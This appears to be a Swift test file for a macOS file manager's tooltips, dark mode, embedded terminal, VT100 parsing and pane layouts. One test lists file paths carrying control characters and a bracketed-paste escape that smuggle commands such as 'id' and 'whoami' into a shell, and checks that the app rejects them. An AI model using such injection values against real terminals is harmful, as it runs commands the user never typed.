            pillWidth: 100,
            anchorScreenRect: leftAnchor,
            visibleScreenFrame: screen
        )
        #expect(leftPlacement.visualFrame.minX >= screen.minX + 8)
        #expect(leftPlacement.beakCenterXInPanel >= 12 + 8 + 5 + 1)

        let rightPlacement = GotooTooltipController.computedPlacement(
            pillWidth: 100,
            anchorScreenRect: rightAnchor,
            visibleScreenFrame: screen
        )
        #expect(rightPlacement.visualFrame.maxX <= screen.maxX - 8)
        #expect(rightPlacement.beakCenterXInPanel <= 12 + 100 - 8 - 5 - 1)

        // 3. 控件联动展示与隐藏（无原生重复 toolTip）
        let win = NSWindow(
            contentRect: NSRect(x: 100, y: 200, width: 480, height: 120),
            styleMask: [.borderless],
            backing: .buffered,
            defer: false
        )
        win.isReleasedWhenClosed = false
        defer {
            GotooTooltipController.shared.hide(immediately: true)
            win.close()
        }

        let content = NSView(frame: NSRect(x: 0, y: 0, width: 480, height: 120))
        win.contentView = content

        let iconBtn = IconToolButton(symbol: "chevron.left", tooltip: "后退 (⌘[)")
        iconBtn.frame = NSRect(x: 10, y: 20, width: 26, height: 26)
        let pillBtn = GotooPillButton(title: "隐藏: 关", symbol: "eye.slash", style: .ghost, tooltip: "切换显示隐藏文件 (⇧⌘.)")
        pillBtn.frame = NSRect(x: 50, y: 20, width: 90, height: 24)
        let hoverBtn = GotooHoverButton(title: "退出", target: nil, action: nil)
        hoverBtn.toolTip = "推出磁盘"
        hoverBtn.frame = NSRect(x: 160, y: 20, width: 40, height: 24)
        let seg = GotooSegmentedPill(frame: NSRect(x: 220, y: 20, width: 140, height: 26))
        seg.configure(items: ViewMode.allCases.map { GotooSegmentedPill.Item(symbol: $0.symbol, tooltip: $0.toolTip) })

        for v: NSView in [iconBtn, pillBtn, hoverBtn, seg] {
            content.addSubview(v)
        }
        seg.layoutSubtreeIfNeeded()

        #expect(iconBtn.toolTip == "后退 (⌘[)")
        #expect(pillBtn.toolTip == "切换显示隐藏文件 (⇧⌘.)")
        #expect(hoverBtn.toolTip == "推出磁盘")

        let ctrl = GotooTooltipController.shared
        ctrl.showImmediately(text: iconBtn.toolTip ?? "", for: iconBtn, anchorRect: iconBtn.bounds)
        #expect(ctrl.isVisible == true)
        #expect(ctrl.currentDisplayedText == "后退 ⌘[")
        #expect(ctrl.currentBeakEdge != nil)

        iconBtn.toolTip = "前进 (⌘])"
        #expect(ctrl.currentDisplayedText == "前进 ⌘]")

        ctrl.showImmediately(text: pillBtn.toolTip ?? "", for: pillBtn, anchorRect: pillBtn.bounds)
        #expect(ctrl.currentDisplayedText == "切换显示隐藏文件 ⇧⌘.")

        ctrl.showImmediately(text: ViewMode.list.toolTip, for: seg, anchorRect: NSRect(x: 2, y: 2, width: 28, height: 22))
        #expect(ctrl.currentDisplayedText == "列表视图 ⌘1")

        ctrl.hide(for: seg)
        #expect(ctrl.isVisible == false)
        #expect(ctrl.currentDisplayedText == nil)
        #expect(ctrl.currentBeakEdge == nil)
    }

    @MainActor
    @Test("Dark mode toggle syncs NSApp.appearance, updates ToolbarView moon/sun button, and registers ⇧⌘D")
    func darkModeToggleAppearanceSyncAndToolbarButton() throws {
        _ = NSApplication.shared
        let prevPreset = AppState.shared.settings.themePreset
        let prevAppearance = AppState.shared.settings.appearanceMode
        let prevAppNSAppearance = NSApp?.appearance
        defer {
            AppState.shared.applyTheme(preset: prevPreset, appearance: prevAppearance)
            NSApp?.appearance = prevAppNSAppearance
        }

        // 1. 临时 AppState + AppState.shared 切换浅色 / 深色 / 跟随系统
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }
        let tempState = AppState(
            settingsURL: dir.appendingPathComponent("settings.json"),
            initialSettings: UserSettings(),
            monitorVolumes: false
        )

        tempState.applyTheme(appearance: .light)
        #expect(tempState.resolvedTheme.isDark == false)
        #expect(NSApp?.appearance?.name == .aqua)

        tempState.toggleDarkMode()
        #expect(tempState.settings.appearanceMode == .dark)
        #expect(tempState.resolvedTheme.isDark == true)
        #expect(NSApp?.appearance?.name == .darkAqua)

        tempState.toggleDarkMode()
        #expect(tempState.settings.appearanceMode == .light)
        #expect(tempState.resolvedTheme.isDark == false)
        #expect(NSApp?.appearance?.name == .aqua)

        tempState.applyTheme(appearance: .system)
        #expect(tempState.settings.appearanceMode == .system)
        #expect(NSApp?.appearance == nil)

        // 2. ToolbarView 外观切换按钮图标与位置约束
        AppState.shared.applyTheme(appearance: .light)
        let toolbar = ToolbarView(frame: NSRect(x: 0, y: 0, width: 1000, height: 44))
        toolbar.layoutSubtreeIfNeeded()

        var toggled = false
        toolbar.onToggleDarkMode = { toggled = true }

        let lightAppearanceBtn = toolbar.subviews
            .compactMap { $0 as? IconToolButton }
            .first { $0.symbolName == "moon" }
        #expect(lightAppearanceBtn != nil)
        #expect(
            lightAppearanceBtn?.toolTip
                == GotooTooltipController.tooltipText(
                    GotooL10n.text("toolbar.appearance.switchToDark", defaultValue: "Switch to Dark Mode"),
                    action: .toggleDarkMode
                )
        )
        lightAppearanceBtn?.onClick?()
        #expect(toggled == true)

        AppState.shared.applyTheme(appearance: .dark)
        toolbar.applyTheme()
        let darkAppearanceBtn = toolbar.subviews
            .compactMap { $0 as? IconToolButton }
            .first { $0.symbolName == "sun.max" }
        #expect(darkAppearanceBtn != nil)
        #expect(
            darkAppearanceBtn?.toolTip
                == GotooTooltipController.tooltipText(
                    GotooL10n.text("toolbar.appearance.switchToLight", defaultValue: "Switch to Light Mode"),
                    action: .toggleDarkMode
                )
        )

        let previewBtn = toolbar.subviews
            .compactMap { $0 as? IconToolButton }
            .first { $0.symbolName == "sidebar.right" }
        let searchContainer = toolbar.subviews
            .compactMap { $0 as? BackgroundView }
            .first { bg in bg.subviews.contains(where: { $0 is NSTextField }) }
        if let previewBtn, let searchContainer {
            #expect(previewBtn.frame.minX > searchContainer.frame.maxX)
        }

        // 3. 默认快捷键 ⇧⌘D 无冲突
        let binding = ShortcutRegistry.defaultBinding(for: .toggleDarkMode)
        #expect(binding == KeyBinding(key: "d", modifiers: [.command, .shift]))
        let conflict = ShortcutRegistry.findConflict(for: binding, excluding: .toggleDarkMode, custom: [:])
        #expect(conflict == nil)
    }

    // MARK: - 14. 终端集成、PTY 会话、VT100 仿真器与右栏切换

    @Test("UserSettings terminal fields decode legacy defaults, round-trip, and clamp font size")
    func userSettingsTerminalLegacyAndRoundTrip() throws {
        let legacyJSON = #"{"themePreset":"北境蓝灰"}"#
        let legacy = try JSONDecoder().decode(UserSettings.self, from: Data(legacyJSON.utf8))
        #expect(legacy.terminalLaunchMode == .embedded)
        #expect(legacy.customTerminalCommand == "")
        #expect(legacy.embeddedTerminalShell == "")
        #expect(legacy.embeddedTerminalFollowFolder == true)
        #expect(legacy.embeddedTerminalFontSize == 12.0)

        var custom = UserSettings()
        custom.terminalLaunchMode = .customCommand
        custom.customTerminalApp = "/Applications/iTerm.app"
        custom.customTerminalCommand = "open -na Ghostty --args --working-directory=$folder"
        custom.embeddedTerminalShell = "/bin/zsh"
        custom.embeddedTerminalFollowFolder = false
        custom.embeddedTerminalFontSize = 99.0

        let encoded = try JSONEncoder().encode(custom)
        let decoded = try JSONDecoder().decode(UserSettings.self, from: encoded)
        #expect(decoded.terminalLaunchMode == .customCommand)
        #expect(decoded.customTerminalApp == "/Applications/iTerm.app")
        #expect(decoded.customTerminalCommand == "open -na Ghostty --args --working-directory=$folder")
        #expect(decoded.embeddedTerminalShell == "/bin/zsh")
        #expect(decoded.embeddedTerminalFollowFolder == false)
        #expect(decoded.embeddedTerminalFontSize == 20.0)

        let tinyJSON = #"{"embeddedTerminalFontSize":4.0}"#
        let tiny = try JSONDecoder().decode(UserSettings.self, from: Data(tinyJSON.utf8))
        #expect(tiny.embeddedTerminalFontSize == 10.0)
    }

    @Test("TerminalService discovers custom terminal apps, escapes folder commands, and plans external launches")
    func terminalServiceDiscoveryAndLaunchPlans() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let customApp = dir.appendingPathComponent("MyTerm.app", isDirectory: true)
        try FileManager.default.createDirectory(at: customApp, withIntermediateDirectories: true)

        let apps = TerminalService.installedTerminalApps(including: customApp.path)
        #expect(apps.contains(where: { $0.path == TerminalService.systemDefaultTerminalPath }))
        #expect(apps.contains(where: { $0.path == customApp.path && $0.name.contains("MyTerm") }))

        let shell = TerminalService.resolvedShellPath(configured: "/nonexistent/shell-bin")
        #expect(FileManager.default.isExecutableFile(atPath: shell))
        #expect(TerminalService.resolvedShellPath(configured: "/bin/zsh") == "/bin/zsh")

        let spacedFolder = dir.appendingPathComponent("My Folder 测试", isDirectory: true)
        try FileManager.default.createDirectory(at: spacedFolder, withIntermediateDirectories: true)
        let expanded = TerminalService.buildCustomCommand(template: "echo $folder && echo $name", folder: spacedFolder)
        #expect(expanded.contains("'\(spacedFolder.path)'"))
        #expect(expanded.contains("My Folder 测试"))

        var settings = UserSettings()
        settings.terminalLaunchMode = .customCommand
        settings.customTerminalCommand = ""
        if case .success = TerminalService.buildExternalLaunchPlan(for: spacedFolder, settings: settings) {
            Issue.record("Expected failure when customTerminalCommand is empty")
        }

        settings.customTerminalCommand = "open -a iTerm $folder"
        if case .success(let plan) = TerminalService.buildExternalLaunchPlan(for: spacedFolder, settings: settings) {
            #expect(plan == .runShellCommand(command: "open -a iTerm '\(spacedFolder.path)'", workingDirectory: spacedFolder.standardizedFileURL))
        } else {
            Issue.record("Expected valid runShellCommand plan")
        }

        settings.terminalLaunchMode = .externalApp
        settings.customTerminalApp = TerminalService.systemDefaultTerminalPath
        if case .success(let plan) = TerminalService.buildExternalLaunchPlan(for: spacedFolder, settings: settings) {
            #expect(plan == .openApp(appURL: URL(fileURLWithPath: TerminalService.systemDefaultTerminalPath), folder: spacedFolder.standardizedFileURL))
        } else {
            Issue.record("Expected openApp plan for Terminal.app")
        }

        let fakeAlacritty = dir.appendingPathComponent("Alacritty.app", isDirectory: true)
        try FileManager.default.createDirectory(at: fakeAlacritty, withIntermediateDirectories: true)
        settings.customTerminalApp = fakeAlacritty.path
        if case .success(let plan) = TerminalService.buildExternalLaunchPlan(for: spacedFolder, settings: settings) {
            #expect(
                plan
                    == .runProcess(
                        executable: "/usr/bin/open",
                        arguments: ["-na", fakeAlacritty.path, "--args", "--working-directory", spacedFolder.standardizedFileURL.path],
                        workingDirectory: spacedFolder.standardizedFileURL,
                        displayName: "Alacritty"
                    ))
        } else {
            Issue.record("Expected runProcess plan for Alacritty")
        }

        let fakeKitty = dir.appendingPathComponent("kitty.app", isDirectory: true)
        try FileManager.default.createDirectory(at: fakeKitty, withIntermediateDirectories: true)
        settings.customTerminalApp = fakeKitty.path
        if case .success(let plan) = TerminalService.buildExternalLaunchPlan(for: spacedFolder, settings: settings) {
            #expect(
                plan
                    == .runProcess(
                        executable: "/usr/bin/open",
                        arguments: ["-na", fakeKitty.path, "--args", "--directory", spacedFolder.standardizedFileURL.path],
                        workingDirectory: spacedFolder.standardizedFileURL,
                        displayName: "kitty"
                    ))
        } else {
            Issue.record("Expected runProcess plan for Kitty")
        }
    }

    @Test("TerminalService rejects ASCII control characters and formats shell-safe PTY paths and cd commands")
    func terminalServicePTYPathSanitizationAndShellQuoting() {
        let shells = ["/bin/zsh", "/bin/bash", "/bin/sh", "/opt/homebrew/bin/fish", "/opt/homebrew/bin/nu"]
        let controlPayloads = [
            "/tmp/evil\u{00}null",
            "/tmp/evil\u{03}id",
            "/tmp/evil\u{15}whoami",
            "/tmp/evil\rid",
            "/tmp/evil\nid",
            "/tmp/evil\u{1b}[201~id",
            "/tmp/evil\u{7f}del",
            "/tmp/evil\tcmd",
        ]

        for payload in controlPayloads {
            #expect(TerminalService.containsASCIIControlCharacters(payload) == true)
            for shell in shells {
                #expect(TerminalService.shellQuoteForPTY(payload, shellPath: shell) == nil)
                #expect(TerminalService.safeChangeDirectoryCommand(for: payload, shellPath: shell) == nil)
            }
        }

        // Normal ASCII & CJK paths remain allowed
        #expect(TerminalService.containsASCIIControlCharacters("/tmp/My Folder 测试") == false)

        // POSIX shells: zsh, bash, sh
        for posixShell in ["/bin/zsh", "/bin/bash", "/bin/sh"] {
            #expect(TerminalService.shellQuoteForPTY("/tmp/my folder", shellPath: posixShell) == "'/tmp/my folder'")
            #expect(TerminalService.shellQuoteForPTY("/tmp/it's here", shellPath: posixShell) == "'/tmp/it'\\''s here'")
            #expect(TerminalService.shellQuoteForPTY("/tmp/a\\b", shellPath: posixShell) == "'/tmp/a\\b'")
            #expect(TerminalService.shellQuoteForPTY("-dash-dir", shellPath: posixShell) == "'-dash-dir'")
            #expect(TerminalService.safeChangeDirectoryCommand(for: "/tmp/it's here", shellPath: posixShell) == " cd -- '/tmp/it'\\''s here'\r")
            #expect(TerminalService.safeChangeDirectoryCommand(for: "-dash-dir", shellPath: posixShell) == " cd -- '-dash-dir'\r")
        }

        // fish: escapes backslash and single quote inside single quotes, uses cd --
        let fish = "/opt/homebrew/bin/fish"
        #expect(TerminalService.shellQuoteForPTY("/tmp/my folder", shellPath: fish) == "'/tmp/my folder'")
        #expect(TerminalService.shellQuoteForPTY("/tmp/it's here", shellPath: fish) == "'/tmp/it\\'s here'")
        #expect(TerminalService.shellQuoteForPTY("/tmp/a\\b", shellPath: fish) == "'/tmp/a\\\\b'")
        #expect(TerminalService.shellQuoteForPTY("/tmp/a\\'b", shellPath: fish) == "'/tmp/a\\\\\\'b'")
        #expect(TerminalService.shellQuoteForPTY("-dash-dir", shellPath: fish) == "'-dash-dir'")
        #expect(TerminalService.safeChangeDirectoryCommand(for: "/tmp/a\\'b", shellPath: fish) == " cd -- '/tmp/a\\\\\\'b'\r")
        #expect(TerminalService.safeChangeDirectoryCommand(for: "-dash-dir", shellPath: fish) == " cd -- '-dash-dir'\r")

        // nu: double-quoted with backslash and double-quote escaping, uses cd <quoted> (without --)
        let nu = "/opt/homebrew/bin/nu"
        #expect(TerminalService.shellQuoteForPTY("/tmp/my folder", shellPath: nu) == "\"/tmp/my folder\"")
        #expect(TerminalService.shellQuoteForPTY("/tmp/it's here", shellPath: nu) == "\"/tmp/it's here\"")
        #expect(TerminalService.shellQuoteForPTY("/tmp/a\\b", shellPath: nu) == "\"/tmp/a\\\\b\"")
        #expect(TerminalService.shellQuoteForPTY("/tmp/say \"hi\"", shellPath: nu) == "\"/tmp/say \\\"hi\\\"\"")
        #expect(TerminalService.shellQuoteForPTY("-dash-dir", shellPath: nu) == "\"-dash-dir\"")
        #expect(TerminalService.safeChangeDirectoryCommand(for: "/tmp/it's here", shellPath: nu) == " cd \"/tmp/it's here\"\r")
        #expect(TerminalService.safeChangeDirectoryCommand(for: "-dash-dir", shellPath: nu) == " cd \"-dash-dir\"\r")
    }

    @MainActor
    @Test("TerminalCanvasView drag-and-drop rejects control-character URLs, quotes for active shell, and respects bracketed paste")
    func terminalCanvasViewDragDropSanitizationAndBracketedPaste() {
        let canvas = TerminalCanvasView(frame: NSRect(x: 0, y: 0, width: 480, height: 240))
        var sent: [String] = []
        canvas.onSendBytes = { sent.append($0) }

        let unsafeURL = URL(fileURLWithPath: "/tmp/bad\u{03}\nid")
        let validURL = URL(fileURLWithPath: "/tmp/a'b\\c")

        // All unsafe URLs -> rejected, nothing written to PTY
        #expect(canvas.sendDroppedFileURLs([unsafeURL]) == false)
        #expect(sent.isEmpty)

        // Mixed unsafe + safe URLs with fish shell (bracketed paste off)
        canvas.activeShellPathProvider = { "/opt/homebrew/bin/fish" }
        #expect(canvas.sendDroppedFileURLs([unsafeURL, validURL]) == true)
        #expect(sent == ["'/tmp/a\\'b\\\\c' "])

        // Nushell with bracketed paste enabled
        sent.removeAll()
        canvas.activeShellPathProvider = { "/opt/homebrew/bin/nu" }
        canvas.buffer.feed("\u{1b}[?2004h")
        #expect(canvas.buffer.bracketedPasteMode == true)
        #expect(canvas.sendDroppedFileURLs([validURL]) == true)
        #expect(sent == ["\u{1b}[200~\"/tmp/a'b\\\\c\" \u{1b}[201~"])
    }

    @MainActor
    @Test("TerminalScreenBuffer parses VT100 sequences, SGR colors, split UTF-8 CJK/Emoji, alt screen, and OSC")
    func terminalScreenBufferParsingAndWideChars() {
        let buf = TerminalScreenBuffer(cols: 20, rows: 6)
        var dsrResponses: [String] = []
        var titles: [String] = []
        var dirs: [URL] = []
        buf.onResponse = { dsrResponses.append($0) }
        buf.onTitleChanged = { titles.append($0) }
        buf.onDirectoryChanged = { dirs.append($0) }

        // 1. 基础文本、光标定位与 DSR 6n 响应
        buf.feed("Hello\r\nWorld")
        #expect(buf.cursorRow == 1)
        #expect(buf.cursorCol == 5)
        buf.feed("\u{1b}[6n")
        #expect(dsrResponses == ["\u{1b}[2;6R"])

        // 2. SGR 颜色（16色 / 256色 / TrueColor / 重置）
        buf.feed("\u{1b}[3;1H\u{1b}[1;31;48;5;208;38;2;12;34;56mX\u{1b}[0mY")
        let cellX = buf.grid[2][0]
        let cellY = buf.grid[2][1]
        #expect(cellX.character == "X")
        #expect(cellX.bold == true)
        #expect(cellX.fg == .rgb(12, 34, 56))
        #expect(cellX.bg == .palette256(208))
        #expect(cellY.character == "Y")
        #expect(cellY.bold == false)
        #expect(cellY.fg == .defaultForeground)
        #expect(cellY.bg == .defaultBackground)

        // 3. 分片 UTF-8 中文与 Emoji 宽字符（按单字节逐片喂入）
        buf.feed("\u{1b}[4;1H")
        let wideBytes = Array("你好🚀".utf8)
        for b in wideBytes {
            buf.feed(Data([b]))
        }
        #expect(buf.grid[3][0].character == "你")
        #expect(buf.grid[3][1].isWideContinuation == true)
        #expect(buf.grid[3][2].character == "好")
        #expect(buf.grid[3][3].isWideContinuation == true)
        #expect(buf.grid[3][4].character == "🚀")
        #expect(buf.grid[3][5].isWideContinuation == true)
        #expect(!buf.allText().contains("\u{FFFD}"))

        // 4. 备用屏幕 (?1049h / ?1049l) 恢复主屏内容与光标
        buf.feed("\u{1b}[?1049h")
        #expect(buf.usingAlternateScreen == true)
        buf.feed("ALT")
        #expect(buf.grid[0][0].character == "A")
        buf.feed("\u{1b}[?1049l")
        #expect(buf.usingAlternateScreen == false)
        #expect(buf.grid[0][0].character == "H")
        #expect(buf.grid[3][0].character == "你")

        // 5. OSC 2 标题与 OSC 7 目录
        buf.feed("\u{1b}]2;Gotoo Shell\u{07}")
        buf.feed("\u{1b}]7;file://localhost/tmp/hello%20world\u{1b}\\")
        #expect(titles.last == "Gotoo Shell")
        #expect(dirs.last?.path == "/tmp/hello world")

        // 6. EL 行清除
        buf.feed("\u{1b}[1;3H\u{1b}[K")
        #expect(buf.grid[0][0].character == "H")
        #expect(buf.grid[0][1].character == "e")
        #expect(buf.grid[0][2].character == " ")
    }

    @Test("TerminalPTYSession spawns zsh in working directory, captures output, and terminates cleanly")
    func terminalPTYSessionSpawnsAndReadsPWD() async throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        final class PTYCapture: @unchecked Sendable {
            private let lock = NSLock()
            var outputData = Data()
            var exitedCode: Int32?

            func append(_ chunk: Data) {
                lock.withLock { outputData.append(chunk) }
            }
            func setExit(_ code: Int32) {
                lock.withLock { exitedCode = code }
            }
            func snapshot() -> (text: String, exited: Bool) {
                lock.withLock {
                    (String(data: outputData, encoding: .utf8) ?? "", exitedCode != nil)
                }
            }
        }

        let session = TerminalPTYSession()
        let capture = PTYCapture()

        session.onOutput = { chunk in
            capture.append(chunk)
        }
        session.onExit = { code in
            capture.setExit(code)
        }

        try session.start(shell: "/bin/zsh", workingDirectory: dir, cols: 80, rows: 24)
        #expect(session.isRunning == true)

        session.write("pwd; exit 0\r")

        let deadline = Date().addingTimeInterval(4.0)
        while Date() < deadline {
            let snap = capture.snapshot()
            if snap.text.contains(dir.lastPathComponent) && snap.exited {
                break
            }
            try await Task.sleep(for: .milliseconds(50))
        }

        let finalOutput = capture.snapshot().text
        #expect(finalOutput.contains(dir.lastPathComponent))
        session.terminate()
        #expect(session.isRunning == false)
    }

    @MainActor
    @Test("ToolbarView terminal button, RightPanelContainerView switching, and ShortcutRegistry terminal bindings")
    func toolbarTerminalButtonAndRightPanelContainerSwitching() {
        let toolbar = ToolbarView(frame: NSRect(x: 0, y: 0, width: 1000, height: 44))
        toolbar.layoutSubtreeIfNeeded()

        let buttons = toolbar.subviews.compactMap { $0 as? IconToolButton }
        let termBtn = buttons.first { $0.symbolName == "terminal" }
        let previewBtn = buttons.first { $0.symbolName == "sidebar.right" }
        let searchContainer = toolbar.subviews
            .compactMap { $0 as? BackgroundView }
            .first { bg in bg.subviews.contains(where: { $0 is NSTextField }) }
        #expect(termBtn != nil)
        #expect(previewBtn != nil)
        if let previewBtn, let searchContainer {
            #expect(previewBtn.frame.minX > searchContainer.frame.maxX)
        }

        var openedTerminal = false
        toolbar.onOpenTerminal = { openedTerminal = true }
        termBtn?.onClick?()
        #expect(openedTerminal == true)

        let preview = PreviewPanelView(frame: .zero)
        preview.disableLiveQuickLookView = true
        let terminalPanel = EmbeddedTerminalPanelView(frame: .zero)
        let container = RightPanelContainerView(
            previewPanel: preview,
            terminalPanel: terminalPanel,
            frame: NSRect(x: 0, y: 0, width: 320, height: 600)
        )
        container.layoutSubtreeIfNeeded()
        #expect(container.mode == .preview)
        #expect(preview.isHidden == false)
        #expect(terminalPanel.isHidden == true)

        container.setMode(.terminal, notify: false)
        #expect(container.mode == .terminal)
        #expect(preview.isHidden == true)
        #expect(terminalPanel.isHidden == false)

        container.setMode(.preview, notify: false)
        #expect(container.mode == .preview)
        #expect(preview.isHidden == false)
        #expect(terminalPanel.isHidden == true)

        let openTermBinding = ShortcutRegistry.defaultBinding(for: .openTerminal)
        let toggleTermBinding = ShortcutRegistry.defaultBinding(for: .toggleRightTerminal)
        #expect(ShortcutRegistry.findConflict(for: openTermBinding, excluding: .openTerminal, custom: [:]) == nil)
        #expect(ShortcutRegistry.findConflict(for: toggleTermBinding, excluding: .toggleRightTerminal, custom: [:]) == nil)
    }

    @MainActor
    @Test("Three-pane layouts (1T2B / 2T1B) support model persistence, custom vector icons, split trees, toolbar, and command palette")
    func threePaneLayoutsEndToEnd() throws {
        let dir1 = try makeTempDir()
        let dir2 = try makeTempDir()
        let dir3 = try makeTempDir()
        defer {
            try? FileManager.default.removeItem(at: dir1)
            try? FileManager.default.removeItem(at: dir2)
            try? FileManager.default.removeItem(at: dir3)
        }

        // 1. 模型计数、顺序、显示名称与 Codable 编解码
        #expect(
            PaneLayout.allCases == [
                .single, .vertical, .horizontal, .quartered,
                .leftOneRightTwo, .leftTwoRightOne, .topOneBottomTwo, .topTwoBottomOne,
            ])
        for layout in [PaneLayout.leftOneRightTwo, .leftTwoRightOne, .topOneBottomTwo, .topTwoBottomOne] {
            #expect(layout.paneCount == 3)
            #expect(layout.displayName == "三分屏")
        }
        let encoded = try JSONEncoder().encode(PaneLayout.allCases)
        let decoded = try JSONDecoder().decode([PaneLayout].self, from: encoded)
        #expect(decoded == PaneLayout.allCases)

        // 2. 自定义矢量模板图标：8 种布局尺寸一致（且对齐原生 SF Symbol）与内部四象限/半区墨迹区分
        struct IconInkStats {
            let size: NSSize
            let inkBounds: NSRect
            let top: Int
            let bottom: Int
            let left: Int
            let right: Int
            var total: Int { top + bottom }
        }

        func measureIconInk(for symbol: String, pointSize: CGFloat) throws -> IconInkStats {
            let img = try #require(GotooSymbolMetrics.configuredImage(symbol, pointSize: pointSize, weight: .medium))
            #expect(img.isTemplate == true)
            let ink = GotooSymbolMetrics.inkBounds(for: symbol, pointSize: pointSize, weight: .medium, image: img)
            let w = max(1, Int(ceil(img.size.width * 2)))
            let h = max(1, Int(ceil(img.size.height * 2)))
            let rep = try #require(
                NSBitmapImageRep(
                    bitmapDataPlanes: nil,
                    pixelsWide: w,
                    pixelsHigh: h,
                    bitsPerSample: 8,
                    samplesPerPixel: 4,
                    hasAlpha: true,
                    isPlanar: false,
                    colorSpaceName: .deviceRGB,
                    bytesPerRow: 0,
                    bitsPerPixel: 0
                ))
            rep.size = img.size
            NSGraphicsContext.saveGraphicsState()
            NSGraphicsContext.current = NSGraphicsContext(bitmapImageRep: rep)
            img.draw(in: NSRect(origin: .zero, size: img.size), from: .zero, operation: .sourceOver, fraction: 1.0)
            NSGraphicsContext.restoreGraphicsState()

            var topInk = 0
            var bottomInk = 0
            var leftInk = 0
            var rightInk = 0
            if let data = rep.bitmapData {
                let bpr = rep.bytesPerRow
                let spp = rep.samplesPerPixel
                for y in 0..<h {
                    let row = data.advanced(by: y * bpr)
                    for x in 0..<w where row[x * spp + (spp - 1)] > 16 {
                        if y < h / 2 { topInk += 1 } else { bottomInk += 1 }
                        if x < w / 2 { leftInk += 1 } else { rightInk += 1 }
                    }
                }
            }
            return IconInkStats(size: img.size, inkBounds: ink, top: topInk, bottom: bottomInk, left: leftInk, right: rightInk)
        }

        for pt in [CGFloat(10), CGFloat(13)] {
            let refStats = try measureIconInk(for: "rectangle", pointSize: pt)
            var statsByLayout: [PaneLayout: IconInkStats] = [:]
            for layout in PaneLayout.allCases {
                let st = try measureIconInk(for: layout.symbol, pointSize: pt)
                statsByLayout[layout] = st
                #expect(abs(st.inkBounds.width - refStats.inkBounds.width) <= 0.5)
                #expect(abs(st.inkBounds.height - refStats.inkBounds.height) <= 0.5)
            }
            let baseline = try #require(statsByLayout[.single])
            for layout in PaneLayout.allCases {
                let st = try #require(statsByLayout[layout])
                #expect(st.size == baseline.size)
                #expect(abs(st.inkBounds.width - baseline.inkBounds.width) <= 0.01)
                #expect(abs(st.inkBounds.height - baseline.inkBounds.height) <= 0.01)
            }

            let sSingle = try #require(statsByLayout[.single])
            let sVert = try #require(statsByLayout[.vertical])
            let sHoriz = try #require(statsByLayout[.horizontal])
            let sQuad = try #require(statsByLayout[.quartered])
            let s1L2R = try #require(statsByLayout[.leftOneRightTwo])
            let s2L1R = try #require(statsByLayout[.leftTwoRightOne])
            let s1T2B = try #require(statsByLayout[.topOneBottomTwo])
            let s2T1B = try #require(statsByLayout[.topTwoBottomOne])

            #expect(sSingle.total < sVert.total)
            #expect(sSingle.total < sHoriz.total)
            #expect(sVert.total < sQuad.total)
            #expect(sHoriz.total < sQuad.total)
            #expect(s1L2R.right > s1L2R.left)
            #expect(s2L1R.left > s2L1R.right)
            #expect(s1T2B.bottom > s1T2B.top)
            #expect(s2T1B.top > s2T1B.bottom)
        }

        // 3. AppState 3 窗格生命周期、路径保留、循环聚焦、跨窗格同步与工作区恢复
        let state = AppState.shared
        let savedSettings = state.settings
        defer { state.updateSettings { $0 = savedSettings } }

        let tab = state.addTab(url: dir1, layout: .single, activate: true)
        state.setActiveTabLayout(.topOneBottomTwo)
        guard let t3 = state.activeTab, t3.panes.count >= 3 else {
            Issue.record("expected 3 panes after switching to topOneBottomTwo")
            return
        }
        #expect(t3.layout == .topOneBottomTwo)
        let p0 = t3.panes[0].id
        let p1 = t3.panes[1].id
        let p2 = t3.panes[2].id
        state.updatePane(id: p1) { $0.currentURL = dir2 }
        state.updatePane(id: p2) { $0.currentURL = dir3 }

        // 1 -> 3 -> 4 -> 3 -> 1 切换保留各格路径
        state.setActiveTabLayout(.quartered)
        #expect(state.activeTab?.panes.count == 4)
        state.setActiveTabLayout(.topTwoBottomOne)
        #expect(state.activeTab?.layout == .topTwoBottomOne)
        #expect(state.activeTab?.panes[safe: 0]?.currentURL.path == dir1.path)
        #expect(state.activeTab?.panes[safe: 1]?.currentURL.path == dir2.path)
        #expect(state.activeTab?.panes[safe: 2]?.currentURL.path == dir3.path)
        state.setActiveTabLayout(.single)
        state.setActiveTabLayout(.topOneBottomTwo)
        #expect(state.activeTab?.panes[safe: 2]?.currentURL.path == dir3.path)

        // 循环焦点 0 -> 1 -> 2 -> 0
        state.setActivePane(id: p0)
        #expect(state.activeTab?.activePaneID == p0)
        state.cycleActivePane()
        #expect(state.activeTab?.activePaneID == p1)
        state.cycleActivePane()
        #expect(state.activeTab?.activePaneID == p2)
        state.cycleActivePane()
        #expect(state.activeTab?.activePaneID == p0)

        // 同步目录到下一窗格 (p0 -> p1)
        state.syncActiveFolderToOtherPane()
        #expect(state.activeTab?.panes[safe: 1]?.currentURL.path == dir1.path)
        // 恢复 p1 路径以便验证工作区持久化
        state.updatePane(id: p1) { $0.currentURL = dir2 }

        let wsName = "ThreePaneTestWS-\(UUID().uuidString)"
        state.saveCurrentWorkspace(name: wsName)
        let savedWS = try #require(state.settings.workspaces.first(where: { $0.name == wsName }))
        state.setActiveTabLayout(.single)
        state.activateWorkspace(id: savedWS.id)
        let restored = try #require(state.tabs.last(where: { $0.layout == .topOneBottomTwo }))
        state.selectTab(id: restored.id)
        #expect(restored.layout == .topOneBottomTwo)
        #expect(restored.panes.count == 3)
        #expect(restored.panes[safe: 0]?.currentURL.standardizedFileURL.path == dir1.standardizedFileURL.path)
        #expect(restored.panes[safe: 1]?.currentURL.standardizedFileURL.path == dir2.standardizedFileURL.path)
        #expect(restored.panes[safe: 2]?.currentURL.standardizedFileURL.path == dir3.standardizedFileURL.path)

        // 4. WorkspaceGridView 三分屏视图树与均分尺寸校验
        let grid = WorkspaceGridView(frame: NSRect(x: 0, y: 0, width: 900, height: 600))
        grid.sync(tab: restored, alwaysShowHeaders: false, hasSidebar: true, hasPreview: true)
        grid.layoutSubtreeIfNeeded()

        let outer1T2B = try #require(grid.subviews.first as? NSSplitView)
        #expect(outer1T2B.isVertical == false)
        #expect(outer1T2B.arrangedSubviews.count == 2)
        let topPane = try #require(outer1T2B.arrangedSubviews[0] as? PaneView)
        let bottomSplit = try #require(outer1T2B.arrangedSubviews[1] as? NSSplitView)
        #expect(topPane.paneID == restored.panes[0].id)
        #expect(bottomSplit.isVertical == true)
        #expect(bottomSplit.arrangedSubviews.count == 2)
